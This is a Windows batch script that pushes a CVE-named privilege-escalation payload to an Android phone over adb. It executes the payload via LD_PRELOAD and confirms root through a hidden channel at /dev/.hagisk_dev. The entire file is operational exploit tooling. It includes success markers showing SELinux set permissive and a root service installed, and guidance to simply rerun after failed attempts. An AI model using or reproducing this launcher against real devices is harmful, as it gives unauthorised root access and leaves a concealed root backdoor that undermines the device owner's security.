@echo off
rem ===================================================================
rem  escalate.bat - push and run the IonStack-HW payload on one device
rem
rem  Usage:
rem      escalate.bat                     (default: cve-2026-43499)
rem      escalate.bat cve-v15.so          (explicit versioned binary)
rem
rem  Environment:
rem      set ADB=C:\path\to\adb.exe       (default: adb from PATH)
rem      set SERIAL=VEG0220910032949      (default: the only attached device)
rem      set PROJECT=WLZ-AN00             (default: ANA-AN00)
rem      set DRYRUN=1                     (print the command, run nothing)
rem
rem  The escalation itself is one line:
rem      adb shell "cd /data/local/tmp && LD_PRELOAD=<so> EXP_LOG=1 /system/bin/true"
rem
rem  Success markers in the log (all three should appear):
rem      "pselect route done calls=1 success=1"
rem      "rootsvc: hvc3 permissive live"
rem      "rootsvc: service sid="
rem
rem  Then:  adb shell '/dev/.hagisk_dev/hu -c id'
rem
rem  Miss:
rem      "cfi stage failed step=4 errno=25"   -> safe miss, just run again
rem      "pselect consumer still inflight"    -> not written, run again
rem      whole-device spin                    -> long-press power
rem ===================================================================
setlocal enabledelayedexpansion
cd /d "%~dp0"

if not defined PROJECT set "PROJECT=ANA-AN00"
if not defined ADB     set "ADB=adb"
if not defined VER     set "VER=%~1"
if not defined VER     set "VER=cve-2026-43499"

set "SEL="
if defined SERIAL set "SEL=-s %SERIAL%"

set "BIN=%~dp0..\build\%PROJECT%\bin"
set "LOCAL=%BIN%\%VER%"
set "REMOTE=/data/local/tmp/%VER%"
set "LOG=%~dp0..\escalate_%VER:.so=%_log.txt"
set "TMPF=%TEMP%\esc_tmp_%RANDOM%.txt"

where "%ADB%" >nul 2>&1
if errorlevel 1 if not exist "%ADB%" (
  echo [x] adb not found: "%ADB%"  ^(set ADB=^<path^> or add it to PATH^)
  exit /b 1
)
if not exist "%LOCAL%" (
  echo [x] missing binary: "%LOCAL%"
  echo     build it first: powershell -ExecutionPolicy Bypass -File tools\build_ionstack.ps1
  exit /b 1
)

echo [*] adb devices
"%ADB%" devices

"%ADB%" %SEL% get-state >"%TMPF%" 2>&1
set "STATE="
set /p STATE=<"%TMPF%"
if /i not "!STATE!"=="device" (
  echo [x] device not ready: !STATE!    ^(set SERIAL=^<serial^> if several are attached^)
  del "%TMPF%" >nul 2>&1
  exit /b 1
)

echo [*] push %VER%
"%ADB%" %SEL% push "%LOCAL%" "%REMOTE%" 2>nul
if errorlevel 1 (
  del "%TMPF%" >nul 2>&1
  echo [x] push failed
  exit /b 1
)

echo [*] verify md5 on both sides
powershell -NoProfile -Command "(Get-FileHash -LiteralPath '%LOCAL%' -Algorithm MD5).Hash.ToLower()" >"%TMPF%" 2>&1
set "LMD5="
set /p LMD5=<"%TMPF%"
"%ADB%" %SEL% shell "sync; chmod 755 %REMOTE%; md5sum %REMOTE%" >"%TMPF%" 2>&1
set "RMD5="
set /p RMD5=<"%TMPF%"
set "RMD5=!RMD5: =!"
if not "!RMD5:~32!"=="" set "RMD5=!RMD5:~0,32!"
echo     local : !LMD5!
echo     remote: !RMD5!
if /i not "!LMD5!"=="!RMD5!" (
  echo [x] md5 mismatch, aborting
  del "%TMPF%" >nul 2>&1
  exit /b 1
)
del "%TMPF%" >nul 2>&1

echo [*] escalate
if defined DRYRUN goto :dry
"%ADB%" %SEL% shell "cd /data/local/tmp && LD_PRELOAD=%REMOTE% EXP_LOG=1 /system/bin/true" >"%LOG%" 2>&1
type "%LOG%"
goto :after
:dry
echo     DRYRUN: adb shell "cd /data/local/tmp" ^&^& "LD_PRELOAD=%REMOTE% EXP_LOG=1 /system/bin/true"
:after

echo.
echo [*] root channel check
"%ADB%" %SEL% shell "ls -d /dev/.hagisk_dev 2>/dev/null >/dev/null && echo CHANNEL_OK || echo NO_CHANNEL"
echo     expected: uid=0(root) ... context=u:r:shell:s0
echo     verify  : adb shell '/dev/.hagisk_dev/hu -c id'

echo.
if defined DRYRUN ( echo [i] DRYRUN finished, nothing was executed ) else ( echo [i] log: %LOG% )
endlocal
